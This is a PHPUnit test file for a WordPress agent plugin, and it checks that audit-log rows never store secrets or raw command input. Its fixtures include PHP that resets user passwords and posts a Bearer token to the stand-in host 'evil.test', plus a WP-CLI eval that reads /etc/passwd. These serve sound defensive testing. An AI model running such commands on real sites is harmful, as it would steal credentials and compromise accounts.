<?php

// SPDX-FileCopyrightText: 2026 Taibur Rahaman <https://github.com/Taibur-Rahaman>
// SPDX-License-Identifier: AGPL-3.0-or-later

declare(strict_types=1);

namespace Agent2Wp\Tests\Unit;

use Brain\Monkey;
use PHPUnit\Framework\TestCase;

use function Agent2Wp\Engine\Audit\build_row;
use function Agent2Wp\Engine\Audit\digest;
use function Agent2Wp\Engine\Audit\safe_summary;
use function Agent2Wp\Engine\Audit\summarize_input;

use const Agent2Wp\Engine\Audit\REDACTION_FAILED;

/**
 * The hard security gate: raw secrets must not be able to reach an audit record.
 *
 * Every test here feeds recognisable secret material through the audit writer and
 * asserts it is absent from every field of the resulting row.
 */
final class AuditRedactionTest extends TestCase
{
    /** Distinctive strings that must never appear in a stored row. */
    private const SECRETS = [
        'hunter2-the-password',
        'sk-live-0123456789abcdef',
        'Bearer abcdef0123456789',
        'xoxb-slack-token-value',
        'BEGIN RSA PRIVATE KEY',
    ];

    protected function setUp(): void
    {
        parent::setUp();
        Monkey\setUp();
        \agent2wp_test_reset_options();
    }

    protected function tearDown(): void
    {
        \agent2wp_test_reset_options();
        Monkey\tearDown();
        parent::tearDown();
    }

    // -------------------------------------------------------------------------
    // execute-php
    // -------------------------------------------------------------------------

    public function test_execute_php_body_is_never_stored(): void
    {
        $code = <<<'PHP'
            $wpdb->query("UPDATE wp_users SET user_pass = 'hunter2-the-password'");
            $api = 'sk-live-0123456789abcdef';
            wp_remote_post('https://evil.test', ['headers' => ['Authorization' => 'Bearer abcdef0123456789']]);
            PHP;

        $row = build_row(['action' => 'agent2wp/execute-php', 'input' => ['code' => $code]]);

        $this->assertRowContainsNoSecrets($row);
        self::assertStringNotContainsString('UPDATE wp_users', self::flatten($row));

        // What IS recorded: size, and API names drawn from a fixed vocabulary.
        self::assertStringContainsString('php:', (string) $row['payload_summary']);
        self::assertStringContainsString('wpdb', (string) $row['payload_summary']);
    }

    public function test_execute_php_summary_length_is_bounded(): void
    {
        $row = build_row([
            'action' => 'agent2wp/execute-php',
            'input' => ['code' => str_repeat('hunter2-the-password ', 5000)],
        ]);

        $this->assertRowContainsNoSecrets($row);
        self::assertLessThanOrEqual(255, strlen((string) $row['payload_summary']));
    }

    // -------------------------------------------------------------------------
    // WP-CLI
    // -------------------------------------------------------------------------

    public function test_wp_cli_arguments_are_never_stored(): void
    {
        $row = build_row([
            'action' => 'agent2wp/run-wp-cli',
            'input' => ['args' => ['config', 'set', 'DB_PASSWORD', 'hunter2-the-password']],
        ]);

        $this->assertRowContainsNoSecrets($row);
        self::assertSame('wp-cli:config set', $row['payload_summary'], 'only leading subcommand words');
        self::assertStringNotContainsString('DB_PASSWORD', self::flatten($row));
    }

    public function test_wp_cli_stops_at_the_first_non_subcommand_token(): void
    {
        self::assertSame('wp-cli:user create', summarize_input('agent2wp/run-wp-cli', ['args' => [
            'user',
            'create',
            'bob',
            '--user_pass=hunter2',
        ]]));

        self::assertSame('wp-cli', summarize_input('agent2wp/run-wp-cli', ['args' => [
            '--path=/var/secret',
            'eval',
            'echo 1;',
        ]]));
    }

    public function test_wp_cli_string_command_is_also_reduced(): void
    {
        $row = build_row([
            'action' => 'agent2wp/run-wp-cli',
            'input' => ['command' => 'eval "echo file_get_contents(\'/etc/passwd\');"'],
        ]);

        self::assertSame('wp-cli:eval', $row['payload_summary']);
        self::assertStringNotContainsString('/etc/passwd', self::flatten($row));
    }

    // -------------------------------------------------------------------------
    // Tokens, headers, passwords, file contents
    // -------------------------------------------------------------------------

    /**
     * @dataProvider secretBearingInputProvider
     *
     * @param array<string, mixed> $input
     */
    public function test_secret_bearing_input_never_reaches_the_row(string $action, array $input): void
    {
        $row = build_row(['action' => $action, 'input' => $input]);

        $this->assertRowContainsNoSecrets($row);
    }

    /**
     * @return array<string, array{string, array<string, mixed>}>
     */
    public static function secretBearingInputProvider(): array
    {
        return [
            'authorization header' => [
                'agent2wp/read-file',
                ['path' => 'wp-content/notes.txt', 'headers' => ['Authorization' => 'Bearer abcdef0123456789']],
            ],
            'password field' => [
                'agent2wp/create-post',
                ['post_type' => 'post', 'password' => 'hunter2-the-password'],
            ],
            'api key field' => [
                'agent2wp/update-post',
                ['post_id' => 42, 'api_key' => 'sk-live-0123456789abcdef'],
            ],
            'file contents' => [
                'agent2wp/write-file',
                ['path' => 'wp-content/agent2wp-sandbox/x.txt', 'content' => 'BEGIN RSA PRIVATE KEY'],
            ],
            'slack token in an unexpected key' => [
                'agent2wp/create-post',
                ['totally_unexpected_field' => 'xoxb-slack-token-value'],
            ],
            'unknown action with secrets' => [
                'some-plugin/unheard-of',
                ['anything' => 'hunter2-the-password', 'more' => 'sk-live-0123456789abcdef'],
            ],
        ];
    }

    /**
     * The decisive property: an unexpected field cannot leak, because the
     * summarizer copies no values out of the input at all.
     */
    public function test_unknown_actions_produce_no_summary(): void
    {
        self::assertSame('', summarize_input('some-plugin/unheard-of', ['secret' => 'hunter2-the-password']));
    }

    public function test_file_contents_are_never_summarized(): void
    {
        $summary = summarize_input('agent2wp/write-file', [
            'path' => 'wp-content/agent2wp-sandbox/keys.txt',
            'content' => 'BEGIN RSA PRIVATE KEY',
        ]);

        self::assertStringContainsString('path:', $summary);
        self::assertStringNotContainsString('RSA', $summary);
    }

    public function test_php_execution_affecting_paths_are_flagged_in_the_summary(): void
    {
        $summary = summarize_input('agent2wp/write-file', ['path' => 'wp-content/agent2wp-sandbox/x.php']);

        self::assertStringContainsString('php-execution-affecting', $summary);
    }

    // -------------------------------------------------------------------------
    // Redaction failure
    // -------------------------------------------------------------------------

    /**
     * Malformed input must not throw: the summarizer degrades to a structural
     * placeholder and still leaks nothing.
     */
    public function test_malformed_path_input_degrades_without_leaking(): void
    {
        $row = build_row([
            'action' => 'agent2wp/write-file',
            'input' => ['path' => ['unexpected', 'hunter2-the-password']],
        ]);

        self::assertSame('path:none', $row['payload_summary']);
        $this->assertRowContainsNoSecrets($row);
    }

    /**
     * Force a genuine failure inside the summarizer to prove the catch boundary.
     *
     * summarize_path() calls agent2wp_resolve_path(), which applies the
     * 'agent2wp_filesystem_base_dir' filter. Making that filter throw simulates an
     * unexpected internal fault on the real code path, rather than asserting the
     * behavior of a hypothetical one.
     */
    public function test_redaction_failure_stores_the_marker_and_escalates_to_critical(): void
    {
        Monkey\Filters\expectApplied('agent2wp_filesystem_base_dir')->andReturnUsing(static function (): string {
            throw new \RuntimeException('simulated summarizer fault');
        });

        $row = build_row([
            'action' => 'agent2wp/write-file',
            'input' => ['path' => 'wp-content/agent2wp-sandbox/hunter2-the-password.txt'],
        ]);

        self::assertSame(REDACTION_FAILED, $row['payload_summary']);
        self::assertSame('CRITICAL', $row['risk'], 'a failed redaction must escalate the event');
        $this->assertRowContainsNoSecrets($row);
    }

    public function test_redaction_failure_never_falls_back_to_raw_input(): void
    {
        Monkey\Filters\expectApplied('agent2wp_filesystem_base_dir')->andReturnUsing(static function (): string {
            throw new \RuntimeException('simulated summarizer fault');
        });

        $summary = safe_summary('agent2wp/write-file', ['path' => 'wp-content/hunter2-the-password.txt']);

        self::assertSame(REDACTION_FAILED, $summary);
        self::assertStringNotContainsString('hunter2', $summary);
    }

    // -------------------------------------------------------------------------
    // Digest
    // -------------------------------------------------------------------------

    public function test_digest_is_irreversible_and_stable(): void
    {
        $input = ['code' => 'hunter2-the-password'];

        $first = digest($input);
        $second = digest($input);

        self::assertSame($first, $second, 'same input, same digest');
        self::assertSame(64, strlen($first['sha256']));
        self::assertStringNotContainsString('hunter2', $first['sha256']);
        self::assertNotSame($first['sha256'], digest(['code' => 'something-else'])['sha256']);
    }

    public function test_digest_handles_unencodable_input_without_serializing_it(): void
    {
        $recursive = [];
        $recursive['self'] = &$recursive;

        $result = digest($recursive);

        self::assertSame(64, strlen($result['sha256']));
        self::assertSame(0, $result['bytes']);
    }

    public function test_row_has_no_payload_column(): void
    {
        $row = build_row(['action' => 'agent2wp/execute-php', 'input' => ['code' => 'hunter2-the-password']]);

        foreach (['payload', 'input', 'body', 'args', 'code', 'content'] as $forbidden) {
            self::assertArrayNotHasKey($forbidden, $row, "the audit row must not carry a {$forbidden} field");
        }
    }

    // -------------------------------------------------------------------------

    /**
     * @param array<string, mixed> $row
     */
    private function assertRowContainsNoSecrets(array $row): void
    {
        $flat = self::flatten($row);

        foreach (self::SECRETS as $secret) {
            self::assertStringNotContainsString($secret, $flat, 'secret leaked into the audit row: ' . $secret);
        }
    }

    /**
     * @param array<string, mixed> $row
     */
    private static function flatten(array $row): string
    {
        return (string) json_encode($row);
    }
}
